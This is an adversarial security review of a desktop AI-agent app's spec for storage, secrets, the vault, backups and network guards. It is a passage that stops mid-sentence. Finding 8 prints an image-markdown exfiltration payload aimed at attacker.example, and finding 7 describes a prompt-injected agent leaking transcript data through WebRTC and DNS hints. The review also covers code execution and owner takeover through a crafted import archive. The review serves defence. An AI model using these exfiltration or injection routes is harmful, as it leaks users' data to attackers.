# Adversarial review 06 — storage and secrets (L00, L02, L03)

Coverage: read every line of L00-overview.md, L02-storage.md and L03-secrets-security.md, including
§10 and §11 of each, RECONCILIATION.md (all rows, R74 and R84–R90 in depth) and
`adversarial-review-05-core.md`. Seam checks only: L01 §3.2, §3.6, §4, §5.2, §5.10, §5.13 (headless
CLI); L09 §5.19, §5.20 and the lines that name `vault.locked`; L26 §4.1 (first-run vault branch);
L30 §5.4, §7; L15 §5.8, §5.13; L14 §5.9; L18 §5.14 (bridge pairing); L05 §2.1, §5.3; L24b §2.1 and
the vault lines; L24 and L29 for restore paths. The table index (L02 §2.3), the ID prefix registry,
the hold reasons and the module list (L00) were compared with the other documents by script, not by
reading those documents; the script found no table missing from the index.

## Verdict

One BLOCKER and ten MAJOR, so the spec does not converge in this slice. The BLOCKER is a seam
nobody owned: every renderer command carries an idempotency key, and the Core stores the result and
an unsalted hash of the input of every keyed command, so a revealed secret and a fast hash of the
vault passphrase land in the plaintext database and its backups. The row-MAC design of L03 §5.14 is
sound for the paths review 05 named (seed, import, foreign restore, vault reset, narrowing while
locked, crash between anchor steps all have one outcome), but four things around it are not
settled: a vault that was never initialised blocks every grant for good, the macOS write protocol
cannot run inside a synchronous transaction, a restore made from a boot-failure dialog has no
defined branch, and re-key cannot work in passphrase mode. The other MAJOR findings are leaks at
the edges: `import.sanitize` misses two rows that run code or grant owner access, HTML artifacts
and the image proxy each leave a no-click exfiltration path, and an import or a restore can lose
blobs or revive a revoked device. Every fix below keeps the capability and adds no new one (R58,
R85).

## Counts

| Severity | Count |
| -------- | ----- |
| BLOCKER  | 1     |
| MAJOR    | 10    |
| MINOR    | 13    |

## Review 05 closure

| Review 05 item                                    | State                                                                                                                                                                                                               | Finding         |
| ------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------- |
| core5#1 (unanchored `unsigned` `guardrail_state`) | closed as written: overlay `guardrail_narrowings`, sealing step with the `reset` marker, `row_versions` never rebuilt, L03 §10 #42–#43, L02 §10 #36. Paths the fix did not reach are new findings, not a regression | 2, 3, 4, 12, 13 |
| core5#2 (tool class data)                         | closed: L08 §2.1 `mac`, §5.3 step 3 (`effective = declared ∪ override`), L03 registry row, L02 §5.10. The R89 decline (a disabled tool stays disabled) is consistent                                                | —               |
| core5#7 (`unsandboxed_targets` kind)              | closed: `default` entry with a per-target compiled default and no seeded row (L03 registry, L09 §2.4, L03 §10 #44)                                                                                                  | —               |
| core5#8 (uncovered decision inputs)               | closed: L03 §7 T15 and L09 §5.19 name the tables and the monotone cache rule                                                                                                                                        | —               |
| core5#11 (reset drops narrower values)            | closed: `ask` rules and lower per-agent budgets are kept (L03 registry, L02 §5.10, L03 §10 #44)                                                                                                                     | —               |
| edge5#8 (`mcp-oauth` under the SSRF guard)        | closed as written (L03 §5.11 row, L15 §5.8, L03 §10 #45), but the fix withholds a capability with no opt-in                                                                                                         | 11              |

Row-MAC paths tested for "exactly one outcome": seed, import, foreign restore, vault reset, crash
after write-protocol step 1 and after step 2, narrowing while locked, replay of an older signed
row with the Keychain anchor — each has one outcome and a report. Not settled: same-machine restore
while the vault is not `unlocked` (finding 4), covered deletes while locked (13), re-key and the
non-macOS anchor (5, 12), the seed when the anchor write fails (12).

## Findings

### 1. [BLOCKER] The idempotency store persists revealed secrets and a fast hash of the vault passphrase in the plaintext database and its backups

**Where:** L01 §5.10 ("The Core stores `(key, principal, procedure, input_hash, result)` in the
command's transaction"); L02 §2.2 `idempotency_keys` (`input_hash` "sha256 of canonical input",
`result` "JSON `CommandResult`"), §5.7 (24 h), §5.8 ("A backup is the database"); L30 §5.4 rule 1
("Every write from every feature goes through `runCommand` … `idempotencyKey` = new ULID per user
action"); L03 §3 (`secrets.reveal` → `{ value }`; `vault.setup`, `vault.unlock`,
`vault.setRecoveryPassphrase`, `secrets.set`, `secrets.submitRequested` take values); L01 §3.2
`sensitive` ("input/output never logged, never in `detail`, never in traces").

**Problem:** `sensitive` covers logs, error detail and traces only. Nothing exempts a sensitive
command from the idempotency row, and the renderer attaches a key to every command.

- `secrets.reveal` writes `{ value }` as `idempotency_keys.result`. The API key the user revealed
  is in `koda.db` in clear for 24 h, in freed pages after pruning (no `secure_delete`), in the next
  daily backup for `backup.keep` days, and for ever in a `pre-restore`/`pre-import` copy.
- `vault.unlock { passphrase }` runs at every boot in passphrase mode. Its `input_hash` is one
  SHA-256 over the canonical input, so anyone who reads the database or a backup tests passphrase
  guesses at hash speed and skips scrypt (L03 §5.1, N = 2^17). The same holds for
  `vault.setup` and for `vault.setRecoveryPassphrase`, whose passphrase is the only thing that
  protects a backup copied to another machine (L03 §7 T11 names "scrypt cost" as the control).
- L03 §10 #2 and #8 scan `secrets`, `session_events`, `events` and logs; no test looks at
  `idempotency_keys`, so the suite passes.

This contradicts L03 §5.4 ("values never enter …"), L02 §7 ("only secrets are encrypted") and
AGENTS.md rule 6.

**Fix:** (L01 §5.10 owns it; L02 §2.2, L03 §3 and L30 §5.4 follow.)

1. L01 §3.2 and §5.10: a procedure tagged `sensitive` never writes an `idempotency_keys` row; a key
   sent with it is ignored. State in the `sensitive` row "never persisted outside the vault".
2. L03 §3: `secrets.reveal`, `secrets.copy`, `vault.unlock`, `vault.setup`,
   `vault.setRecoveryPassphrase`, `vault.rekey`, `secrets.set` and `secrets.submitRequested` are
   `sensitive`. The ones that are safe to repeat (`vault.unlock`, `secrets.reveal`, `secrets.copy`)
   are declared `idempotent: true`; `secrets.submitRequested` is already single-answer
   (`secure_form.answered`); `secrets.set` relies on `expectedRev`.
3. L30 §5.4: `runCommand` sends no key for `sensitive` procedures and never retries them
   automatically after hello.
4. L02 §2.2: `input_hash` is an HMAC under a per-boot random key held in memory (rows of an earlier
   boot never match and are pruned), so no stored hash is a guessing oracle for any input.
5. Acceptance (L03 §10 #8 and #21 extended): after reveal, unlock, setup and form submission the
   scan covers every table of `koda.db` and a backup taken afterwards, and finds neither the
   fixture values nor `sha256` of the canonical inputs.

### 2. [MAJOR] A vault that was never initialised blocks every grant for good, and so does every Replace import

**Where:** L03 §4.1 (`uninitialized` leaves only by "first secret needed" or `vault.setup`), §5.14
item 1 ("A command that would write a covered row while the vault is not `unlocked` fails
`vault.locked`"; "applies no `grant` row, and caps every effective mode at `ask`"), §4.3
(`folders.trust` → trusted), §3 (`folders.trust` errors: `folder.forbidden`, `fs.not_found`);
L26 §4.1 (the vault is set up only inside onboarding step 2, and "I'll do this later" skips it);
L02 §5.10 (the export empties `vault_keys`); L20 `code.trustProject`.

**Problem:** "Not `unlocked`" includes `uninitialized` and `unavailable`. A user who skips
onboarding, or who connects only an agent CLI subscription or a local model server, never needs a
secret, so the key is never created. From then on `folders.trust`, "Always allow", raising a mode,
an egress host, a full-access acknowledgement and `tools.setOverride` all fail `vault.locked`, no
trusted folder applies (L03 §5.13 makes trust a precondition of every project and working
directory), modes are capped at `ask`, and no screen leads out: the vault screens are offered for
`locked`, `unreadable` and `unavailable` only. `folders.trust` does not even list the error. The
same state follows every `storage.import`: the archive has no `vault_keys` row, so "repos show
'trust this folder' again" and the trust then fails until the user happens to enter a key.

**Fix:** (L03 §4.1 owns it; L26 §4.1 follows.)

1. Replace the row "uninitialized · first secret needed, desktop, backend secure" with
   "uninitialized · boot, desktop, backend secure → unlocked (key created and wrapped)". The key is
   created at the first boot and at the first boot after an import; L26's silent `vault.setup` in
   step 2 becomes a no-op. Add the missing row for `vault.setup { method: 'safe-storage' }`.
2. In `unavailable` (and on a headless Core before `vault init`) a covered write fails
   `vault.unavailable`, whose screen is the passphrase card; say in L26's "I'll do this later" text
   that permissions cannot be granted until a passphrase is chosen.
3. Add `vault.locked` / `vault.unavailable` to `folders.trust`, `folders.untrust` and L20
   `code.trustProject`.
4. Acceptance: a fresh desktop database with a secure fake backend and no secret stored trusts a
   folder and creates an allow rule; the same after `storage.import`.

### 3. [MAJOR] The macOS write protocol needs an awaited bridge call before the commit, inside a transaction that may not await

**Where:** L03 §5.14 "Write protocol" ("(1) anchor ← … pending; (2) commit the transaction; (3)
anchor ← …"; "steps 1 and 3 are bridge calls"), §3.1 (`vault.rowMac(table, key, canonicalBytes,
tx)` "signs inside the caller's transaction, bumps the guardrail epoch"); L02 §5.3 ("`db.write(fn)`
… runs `fn` synchronously inside `BEGIN IMMEDIATE … COMMIT`. `fn` must not await"); L01 §3.6
(`vault.anchorWrite`, a main-bridge message with a 2 s timeout).

**Problem:** Step 1 must carry `H′`, the hash of `guardrail_state` after the write, and must be
acknowledged by main before the commit. The port computes the new epoch and row version inside the
caller's synchronous transaction, where no bridge answer can be awaited. Holding the transaction
open across the await lets every other task on the Core thread run inside it on the single writer
connection; committing first and writing the anchor after makes a crash between the two look like
a rollback (full failure, every grant deleted). As written the mechanism cannot be built on the one
platform where it is meaningful. Owners that sign inside a larger transaction (`approvals.answer`
with `always-allow`, `agents.create`, an MCP tool sync) all meet this.

**Fix:** (L03 §3.1 and §5.14.) Split the port, no new mechanism:

1. `vault.prepareCovered(changes: { table, key, op }[]) → ticket` (async, under the covered-write
   mutex): reads the current epoch and `row_versions`, computes the next `guardrail_state` bytes
   and `H′` from the keys alone (the hash does not depend on the rows' other content), and performs
   step 1.
2. `vault.rowMac(…, tx, ticket)` inside the caller's `db.write`: signs with the ticket's version
   and fails `db.conflict` (the command retries) if the stored epoch is no longer the ticket's.
3. Step 3 runs after the commit, not awaited by the command; a ticket that is never used is
   harmless (the load accepts `stateHash` as well as `pending.stateHash`).
4. On other platforms the anchor row is written in the same transaction and `prepareCovered`
   returns at once. State this in L02 §5.3 as the one sanctioned pre-step of a write.

### 4. [MAJOR] A restore started while the vault is not `unlocked`, or while the current database cannot be read, has no defined guardrail branch

**Where:** L03 §5.14 lifecycle rows "Restore of a backup whose `vault_keys` this machine cannot
unwrap" and "Restore on the same machine and account" ("the backup's rows verify under the key …
L02 §5.8 lists the covered rows of the backup that allow more than the current ones"); L02 §5.8,
§4.4 step 6; L01 §4 (`failed` → "Restore backup"), §6 ("Migration failed … Restore backup and
quit", safe-mode crashes, DB newer than app); L29 §5.5 (guided recovery); L02 §6 (`SQLITE_CORRUPT`
→ restore).

**Problem:** The same-machine branch needs three things: the MAC key (to verify and re-sign), the
current covered rows (to compute "allow more than the current ones") and a running Core. The usual
reasons to restore are a failed migration, a damaged database, a crash loop and a bad release. In
all of them the restore is chosen from a native dialog at boot: the vault has not been opened, a
passphrase vault is locked, and the current database may be unreadable or newer than the binary.
Neither branch applies. If nothing is done in sealing, the first load finds a signed
`guardrail_state` older than the anchor: full failure, every trusted folder, allow rule and
acknowledgement deleted, modes capped, and one `row_mac.invalid` inbox item per covered row (every
agent, every tool row) that reads as tampering. That is the outcome of the most common restore.

**Fix:** (L03 §5.14 lifecycle owns it; L02 §5.8 and §4.4 step 6 follow.) Three rows, chosen by one
test made before the swap:

1. Vault `unlocked`, current covered rows readable and verified, backup rows verify → the existing
   same-machine row. State that every backup row is re-versioned, not only the wider ones.
2. Anything else (vault not `unlocked`, current database unreadable or newer, backup rows fail) →
   the foreign-restore row: registry reset actions and the sealing step with the `reset` marker.
   The native confirm says "Permissions you granted (trusted folders, Always-allow rules,
   acknowledgements) will have to be granted again"; the restore result lists them like
   `storage.lastImportReport`. Narrower values are kept, nothing is reported as tampering.
3. Acceptance (L02 §10 #34 extended): restore from the migration-failure dialog with a locked
   passphrase vault boots with no allow rule, the backup's `ask` rules kept, no cap and no
   `row_mac.invalid`.

### 5. [MAJOR] `vault.rekey {}` cannot wrap the new key in passphrase mode and silently ends recovery

**Where:** L03 §3 (`vault.rekey` input `{}`), §5.1 (the data key is the only key material kept in
memory), §5.2 ("Re-key … new data key"; "Changing a passphrase only re-wraps the data key";
"Recovery passphrase … the same data key is also wrapped … into `recovery_wrapped_key`"); L02 §2.2
`vault_keys` (`recovery_wrapped_key` per key row); L01 §5.13 (`koda-core vault init |
change-passphrase | rekey`).

**Problem:**

- In passphrase mode the new data key must be sealed under the passphrase KEK. The Core keeps
  neither the passphrase nor the KEK after unlock, and `vault.rekey` takes no input, so the command
  cannot complete on a desktop that uses a passphrase.
- The recovery wrap belongs to the old key row. A new data key needs a new recovery wrap, which
  needs the recovery passphrase. After a rotation `recoverySet` is false, or the stored wrap
  unwraps a retired key that no row uses. A user who set a recovery passphrase, rotated the key and
  later lost the keychain finds that recovery fails and every secret must be re-entered. Nothing
  tells them at rotation time.
- "Changing a passphrase" is stated as a capability and exists in the headless CLI, but the
  contract has no desktop command for it, and `vault.setup` is defined only from `uninitialized`
  and `unavailable`.

**Fix:** (L03 §3, §4.1, §5.2.)

1. `vault.rekey { passphrase?, recoveryPassphrase? }`: `passphrase` is required in passphrase mode
   (`vault.wrong_passphrase` otherwise). When a recovery wrap exists, `recoveryPassphrase` is
   required and the new key is wrapped under it in the first re-key transaction; the alternative
   the user may choose in the dialog is `{ dropRecovery: true }`, which states that recovery is
   being removed. The old key row keeps its wraps until the re-key finishes.
2. `vault.setup` gains a row from `unlocked`: it re-wraps the current data key under the given
   method or passphrase (this is "change passphrase" and "switch method"; no new data key).
3. Acceptance (L03 §10 #5 extended): re-key in passphrase mode, restart, unlock with the same
   passphrase; re-key with a recovery wrap, then unlock by recovery passphrase from `unreadable`.

### 6. [MAJOR] `import.sanitize` leaves two rows that run a program or grant owner access

**Where:** L02 §5.10 `import.sanitize` list and "because an archive is untrusted input that could
otherwise start code"; L03 §7 T12 ("disables everything that runs or widens access"); L05 §2.1
(`runtime_installs.path`, `path_source = 'user'`), §5.3 ("Search order: user path → …"; "run the
version command"; "When: 5 s after boot"); L18 §2 `bridge_pairings (…, is_owner)`, `bridge_codes`,
§5.14 items 1–2 ("`instruction_source` `owner` for an owner pairing").

**Problem:**

- `runtime_installs` is a projection, but an archive may carry a row with `path_source = 'user'`
  and any `path`. Five seconds after the imported database boots, detection runs
  `<path> --version`. The only checks are "regular executable file not inside the data dir"; the
  workspace folder, where the same archive's `workspace/agents/<slug>/…` files were just copied, is
  outside the data dir. That is code execution from an import with no further click. A foreign
  restore has the same path.
- `bridge_pairings` rows survive the import. An archive can name any Telegram, Discord or WhatsApp
  sender id as an owner of a bridge account. The account has no token after import, so the user
  reconnects their bot; from then on that sender's messages start unattended runs with
  `instruction_source = owner`, without the external-instruction limits of L09 §5.6.1. Paired
  devices are emptied by the export for the same reason; bridge pairings are not.

**Fix:** (L02 §5.10; L05 and L18 own the rows and add them under the standing rule of L02 §11.)

1. Delete every `runtime_installs` row (detection rebuilds it; a user path is set again with
   `runtimes.setPath`). L05 §5.3: a candidate inside the workspace folder is never run.
2. Delete every `bridge_pairings` and `bridge_codes` row and list them in the report ("pair again").
   Add both tables to the export's emptied list beside `remote_devices`.
3. L02 §5.10: workspace files copied from an archive never get an executable mode bit.
4. Acceptance (L02 §10 #22 extended): an archive with a `runtime_installs` user path pointing at a
   fixture script and an owner `bridge_pairings` row boots with neither row, and the script's
   marker file is never written.

### 7. [MAJOR] HTML artifacts can reach the network: WebRTC and DNS hints pass CSP and the session egress block

**Where:** L03 §5.10 ("HTML artifacts: rendered … under the same sandbox rules, with L14 §5.9's
CSP; artifacts get no bridge"), §5.8 Egress row, §7 T4 (residual "side channels via timing"), §10
#15; L14 §5.9 ("cannot reach the network"; `script-src 'unsafe-inline' koda-artifact:`); L15 §5.13
("WebRTC is not covered by CSP, so the frame content is served with a prepended bootstrap script
that deletes `RTCPeerConnection` …").

**Problem:** L15 states that CSP does not govern WebRTC and removes the constructors for MCP App
frames. HTML artifacts run agent-written script under the same sandbox and get no such step, on the
desktop or in the device `srcdoc` frame. A page written by a prompt-injected agent opens an
`RTCPeerConnection` with a STUN server name that encodes transcript data, or adds
`<link rel="dns-prefetch">` / `preconnect` hints; neither is a request the `webRequest` handler
sees, and `connect-src 'none'` does not stop them. Images from a tainted run need a click for this
reason (T3); an opened artifact needs none. Acceptance #15 checks `fetch` only.

**Fix:** (L03 §5.10 owns the frame rules; L14 §5.9 and L15 §5.13 link.)

1. One bootstrap, exported beside `frameCsp` and `ARTIFACT_CSP`, is prepended by the `koda-frame:`
   handler, the `koda-artifact:` handler (to every HTML entry) and both device renderers. L15 keeps
   only the link.
2. L03 §5.8 gains two session rows that cover every frame at once: the renderer session uses a
   fixed proxy configuration that reaches nothing (custom protocols are served in process and are
   unaffected), and the WebRTC IP-handling policy is "no non-proxied UDP". With a proxy configured
   the renderer resolves no host names itself.
3. T4 residual: "DNS resolution by the device browser in the PWA".
4. Acceptance (#15 extended, Electron e2e with a packet spy): an artifact that creates an
   `RTCPeerConnection` with a STUN URL and one that carries a `dns-prefetch` link cause no DNS
   query and no packet.

### 8. [MAJOR] The image proxy follows a redirect from an allow-listed host to any host

**Where:** L03 §5.9 (`koda-img`: "served only if the host is in `media_allowlist` or `t` is a valid
… token"), §5.10 ("allow-listed hosts through `koda-img:`"; agent-rendered blocks "only for hosts
in `media_allowlist`"), §5.11 ("Redirects: each hop re-checked"; `image-proxy` and `block-resolve`:
3 redirects), §2 defaults (`secure.gravatar.com`; "`gitlab.com` (avatar paths only)").

**Problem:** The allow-list is checked on the first URL. The redirect re-check is the address rule
only. An allow-listed host that redirects on a caller-chosen parameter (a default-image or `next`
parameter; the default list names an avatar service with one) turns
`![x](https://<allowed>/…?d=https://attacker.example/?q=<data>)` into a Core request to the
attacker with the data in the URL. In an untainted run (R11: the user's own files do not taint)
this needs no click, which is the T3 threat the placeholder exists to stop. Only `gitlab.com` is
limited to a path.

**Fix:** (L03 §5.9–§5.11, §2.)

1. `image-proxy` and `block-resolve` follow a redirect only when the hop's host is in
   `media_allowlist`; any other hop ends as the "Load image from `<host>`" placeholder naming the
   new host. A `media.allowOnce` token covers redirects of its one URL.
2. Default entries carry a path prefix and no query string (the query is dropped before the
   fetch); user entries stay host-wide and the "Always load from this host" dialog says so.
3. Acceptance (#14 extended): an allow-listed fixture host answering 302 to another host produces
   no second request and the placeholder.

### 9. [MAJOR] The steps of an import that run after the swap are not durable: a crash leaves the imported database without its blobs

**Where:** L02 §5.10 ("After the swap: blobs from the archive are added …, workspace files are
copied …, the Core restarts"), §3 (`storage.import` → `{ jobId }`), §4.4 (the table ends at "done →
Core restarts"), §10 #21 ("after the rename … boots … the new one"); §5.6 (write path).

**Problem:** The job that tracks the import is a row of the database that was just replaced. After
the rename nothing records that blobs and workspace files are still to be copied. A crash, a kill
or a power loss during the copy (gigabytes for a real archive) boots the imported database, whose
`blobs` rows have no files: reconcile marks them `missing` and every attachment and artifact shows
"file damaged". No state says the import is incomplete and nothing resumes it. The text also does
not say that archive blobs go through the §5.6 write path, so a file whose name is not the hash of
its bytes would be stored under a wrong id.

**Fix:** (L02 §4.4, §5.10.) Reorder; no new state:

1. Blobs are added in the `preparing` state, before sanitizing, through the §5.6 write path (bytes
   re-hashed; an entry whose hash is not its id rejects the archive). The union is safe before the
   swap for the reason the text gives, and an aborted import leaves row-less files that reconcile
   removes.
2. Workspace files are copied before the swap as well, under the same "only where the target does
   not exist" rule.
3. The import report is written into `koda.db.next` in the sanitizing transaction (say where:
   `kernel_meta` key `import.lastReport`).
4. Acceptance (#21 extended): a crash injected after the rename boots the new database with every
   blob `ok`.

### 10. [MAJOR] Restoring a backup brings back paired devices that were revoked since

**Where:** L02 §5.8, §4.4 sealing steps 1–6 (no step names `remote_devices`); L02 §5.10 (the export
empties `remote_devices`, `remote_pairings`, `remote_push_subscriptions`; a backup does not); L03
§5.14 "Restore on the same machine" (lists only covered rows "that allow more than the current
ones"); L24 (no restore rule).

**Problem:** A revocation is a security action. The user revokes a lost phone, and days later
restores a daily backup taken before the revocation (after a damaged database or a failed update).
The backup's `remote_devices` row is live again with its token hash, so the lost phone reconnects.
The restore confirm lists rules and acknowledgements that come back, but not a remote principal
that comes back. R74's reasoning for covered rows applies unchanged.

**Fix:** (L02 §4.4 sealing; L24 owns the rows.) Sealing step 7 for a restore: every
`remote_devices` row of the backup that is absent or revoked in the current database is revoked in
`koda.db.next` (reason `restore`), with its push subscriptions; when the current database cannot be
read, every device is revoked. `remote_pairings` (pending codes) is emptied. The confirm states the
count ("N devices will have to be paired again"). Acceptance: a backup taken before a revocation,
restored, refuses that device's token.

### 11. [MAJOR] The `mcp-oauth` guard removes sign-in for servers whose authorization server is private or not on port 443, with no opt-in (R58)

**Where:** L03 §5.11 `mcp-oauth` row ("443, `https` only … the only exemption is a URL whose origin
equals the user-configured server origin"), §10 #45 ("a port-8443 metadata URL … refused"); L15
§5.8 ("The issuer confirmation below comes after discovery"); RECONCILIATION R58.

**Problem:** The edge5#8 fix is applied as written and closes the SSRF. It also ends a working
case: a self-hosted MCP server whose identity provider is another origin on the same private
network, or on port 8443. Discovery fails `net.ssrf_blocked` and the user has no way to say "yes,
that is my sign-in server". R58 allows a restriction as a fix only when the user can lift it
knowingly.

**Fix:** (L15 §5.8 owns the flow; L03 §5.11 the row.) Use the confirmation L15 already has, moved
before the fetch: when the guard would refuse an authorization-server origin for its address or
port (never for its scheme), discovery stops with `mcp.issuer_confirmation_required { origin,
reason }`; the local-desktop dialog shows the origin and "this is a private address"; on
confirmation the origin is stored on the server row as user-configured and the exemption of the
`mcp-oauth` row reads "the user-configured server origin or a confirmed issuer origin". Metadata
addresses stay refused. Acceptance #45: the 8443 and private-address fixtures succeed after the
confirmation and send nothing before it.

### 12. [MINOR] The anchor's residual statement is inaccurate off macOS, and four anchor outcomes are undefined

**Where:** L03 §5.14 ("it adds nothing against a process that can unwrap the data key, which on
those platforms is any process of the user"; "a sealing step that runs while the vault is locked
writes it in clear"; lifecycle rows "Re-key" and "Anchor unreadable (macOS …)"; "Sealing step … for
the seed … no previous anchor"), §7 T15, §10 #43.

**Problem:**

- On Windows, Linux and a headless Core the anchor is in the same file as the rows. A process that
  cannot unwrap the key (passphrase mode) can still write back an old `guardrail.anchor` value with
  the old rows, or write a clear anchor with a `reset` marker; both verify. Acceptance #43 holds
  only with the Keychain. The conclusion ("meaningful on macOS only") is stated; the reason given
  is wrong for passphrase vaults.
- Re-key does not say the sealed anchor is re-sealed under the new key; once the old key is retired
  it cannot be read. No row says what an undecryptable or missing anchor does off macOS.
- The seed has no outcome for a failed `vault.anchorWrite` (import aborts, vault reset falls to
  "Anchor unreadable").
- In "Anchor unreadable" an `unsigned` `guardrail_state` is processed as the reset case after the
  confirmation. The list shown is "rows that allow more than their defaults", which is empty when
  narrowings were removed, so the user confirms an empty list.

**Fix:** (L03 §5.14, §7.) Rewrite the residual: "off macOS the anchor is stored with the rows, so
it detects nothing that a writer of the database does, whatever the wrap method". Add to the Re-key
row "the sealed anchor is re-sealed in the first batch". Make "Anchor unreadable" platform-neutral
(missing, undecryptable or, at the seed, not writable) with the one outcome it already has. Its
confirmation text adds "settings that were stricter than the defaults (an engaged kill switch, ask
rules, lower modes and budgets, extra denied paths) may have been removed; check them".

### 13. [MINOR] Revoking a grant and deleting a covered row while the vault is locked, or while main does not answer, have no outcome

**Where:** L03 §5.14 item 1 ("a `grant` row is never written while locked"; overlay `tbl` = "a
`COVERED_ROWS` table of kind `default`"), write protocol ("any other covered write fails
`vault.locked`"), §4.3 ("`folders.untrust` → untrusted (tools and config reading stop at once)"),
§3 (`folders.untrust` errors "—"); L09 §5.19 "Writes"; L08 tool sync; L10 agent deletion.

**Problem:** A delete is a covered write. While main does not answer the anchor call the vault is
`unlocked`, so grants are live, and deleting an allow rule, untrusting a folder or revoking an
acknowledgement fails; `folders.untrust` cannot fail by its contract. While locked the same calls
fail and the grant returns at unlock. System deletes of `default` rows (an MCP sync that drops a
tool, deleting an agent) are not "a command" and are not named at all; a signed row deleted while
locked is later reported `deleted` and caps every mode.

**Fix:** (L03 §2, §5.14 item 1.) The overlay takes one more shape, `col = '*'`, `value =
'revoked'`, allowed for any covered table: the decision cache treats the row as absent, and the
merge at unlock performs the signed delete. Revocations and system deletes take that path whenever
a signed delete is not possible. No path can widen through it: for a `default` table the overlay
row hides the row only from listings, and decisions keep the narrower of the stored value and the
default until the merge (a disabled tool stays disabled).

### 14. [MINOR] `instance.id` and the other machine-local `kernel_meta` keys travel with an imported or foreign database

**Where:** L02 §2.2 ("`instance.id` … changes only on 'delete everything'"), §4.4, §5.10 (neither
the export nor sealing names `kernel_meta`); L03 §5.1 (row-MAC salt), §5.14 (Keychain item
`dev.koda.guardrail-anchor.<instance.id>`; "goes in as `pending` of the current anchor"); L30 §4.1
("`hello.instanceId` … differs … (wipe, restore, import)").

**Problem:** The replaced database is the archive's file, so it carries the source's `instance.id`,
`boot.*`, `backup.lastAt` and `recount.lastAt`. On macOS the sealing step writes the marker into
the item named by the current id, and the next boot looks for the item named by the archive's id:
"Anchor unreadable" and a cap after every import, against "reset case, no cap". Two machines that
import one archive share an id. L30 expects the id to change on import; L02 says it never does.

**Fix:** (L02 §4.4 sealing.) Step 8: `instance.id` is set to the replaced database's value;
`boot.*`, `backup.lastAt`, `recount.lastAt` are reset; `guardrail.anchor` is written by step 6 only.
The export removes `guardrail.anchor` in its emptying step (§5.10 list, §10 #11). L30 §4.1 names
only `dataEpoch` for restore and import.

### 15. [MINOR] Renderer rules contradict the frame rules twice

**Where:** L03 §5.8 Egress ("cancels every request whose scheme is not …") against §5.10 ("an MCP
App whose resource declares connect domains gets those of them the user allowed"); §5.8 Navigation
("`will-frame-navigate`: `preventDefault` unless the target is `app://koda/`") against §5.10
("blocks every frame navigation after the first load").

**Problem:** An allowed `https:` request from an MCP App frame is cancelled by the session handler,
so the declared capability cannot work. The first load of a `koda-frame:` or `koda-artifact:`
frame is itself a frame navigation and is prevented by the table as written.

**Fix:** (L03 §5.8.) Navigation row: "… or the first navigation of a frame to its registered
`koda-frame://<id>/` or `koda-artifact://<token>/` URL". Egress row: "… except an `https:` request,
port 443, to a host name (no IP literal, no `localhost`) in the connect list registered for the
`koda-frame:` frame that initiated it". Residual in T4: those hosts are resolved by the renderer.

### 16. [MINOR] SSRF guard: the proxy path voids pinning, the address list has gaps, and one consumer has no row

**Where:** L03 §5.11 rules "Pinning", "Proxy", "Address check"; §3.1 (`net.guardedFetch` "Used by
L03, L08, L13, L14"; the consumer table has no L14 row).

**Problem:** With `HTTPS_PROXY` set the proxy resolves the name again, so the address the Core
checked is not the one reached and "DNS rebinding cannot swap it" is false. The list omits NAT64
(`64:ff9b::/96`), 6to4 (`2002::/16`), Teredo, `192.0.0.0/24`, `198.18.0.0/15` and `240.0.0.0/4`,
several of which embed an IPv4 address. L14 is named as a user without a consumer.

**Fix:** Proxy row: "the Core opens a `CONNECT` tunnel to the checked IP literal and sends the
name as Host and SNI; a proxy that refuses IP targets makes the fetch fail `net.ssrf_blocked`".
Address row: "reject every address that is not global unicast per the IANA special-purpose
registries, and any IPv6 form that embeds a rejected IPv4 address". Add the L14 row or remove L14
from §3.1.

### 17. [MINOR] At `critical` disk the commands that stop work are not exempt from `db.readonly`

**Where:** L02 §5.12 ("commands fail with `db.readonly` except deletes, archive, settings and
`storage.*` cleanup"), §10 #15; L03 §5.14 item 1 ("`guardrails.engageKillSwitch` therefore never
fails"). No other document mentions `db.readonly`.

**Fix:** L02 §5.12: the exempt set is "commands that stop or narrow": run stop and cancel, the kill
switch, an approval answered `deny`, pausing an agent or an automation, narrowings (overlay),
`vault.*`, deletes, archive, settings and `storage.*` cleanup. Acceptance #15 adds the kill switch
and `runs.cancel` at 50 MiB.

### 18. [MINOR] L03 §5.5 is not "the only environment list"

**Where:** L03 §5.5 ("This is the only environment list"; "Browser driver (L23): base only");
L09 §5.10 (`npm_config_cache`, `PIP_CACHE_DIR`, `GOMODCACHE`, `CARGO_HOME`, `GRADLE_USER_HOME`,
`YARN_CACHE_FOLDER`); L15 §5.17 (`UV_PYTHON_INSTALL_DIR`, `UV_CACHE_DIR`); L23 §5.1 and L02 §5.1
(`PLAYWRIGHT_BROWSERS_PATH`).

**Fix:** Add the three sets to the "Additions per consumer" table (agent shell: the sandbox cache
variables of L09 §5.10; MCP stdio: the managed-runtime variables of L15 §5.17; browser driver:
`PLAYWRIGHT_BROWSERS_PATH`), and a static test that every environment variable name set by a spawn
in `src/core` appears in the table.

### 19. [MINOR] Vault contract: overloaded codes, missing rows, one undefined status

**Where:** L03 §3, §3.3, §4.1, §5.1, §5.2, §6; L02 §2.2 `secrets`.

**Problem and fix, one line each:**

- `vault.locked` is returned while the vault is `unlocked` and main does not answer the anchor
  call; the client then shows the unlock screen. Add `params.reason = 'anchor_unavailable'`.
- §6 uses `vault.unavailable` (not retryable, "no secure OS backend") for a failed scrypt worker,
  which is retryable. Use `core.internal` (retryable) or a `reason`.
- `vault.reset` and `vault.setup` have no row and no error from the states the table omits
  (`unlocked`, `uninitialized`, `unavailable` for reset; an already set-up vault for setup).
- `secrets.status` has the value `unreadable` (L02) that L03 never sets or explains; define it
  (a row whose AEAD fails under its key) or remove it.
- Reset "deletes the ciphertext" of columns declared `NOT NULL` with a foreign key to a key row
  that is being replaced; say "zero-length blob, `key_id` moved to the new key".
- The unlock attempt counter has no stated store; say "in memory, and the delay restarts at its
  highest reached step after a restart" or a `kernel_meta` key.

### 20. [MINOR] Backups: no way to delete one, reconcile can break "undo restore", and two paths bypass path grants

**Where:** L02 §5.7 ("manual until deleted"), §3 (no delete procedure), §5.6 reconcile ("deletes
files with no row … older than 1 h"), §5.8, §3 (`storage.export { destination }` "from L26
`app.chooseFolder('export')`" against §9 "save dialog via `os.pickSave`"; `storage.inspectImport {
path }`, `storage.import { path }`, `storage.importAgents { path }`); L03 §5.8 ("The Core reads a
user file only through a grant").

**Fix:** Add `storage.deleteBackup { id }` (local-only, native confirm) so "until deleted" and the
`backups_keep_deleted` notice have an action. Reconcile skips row-less files newer than the oldest
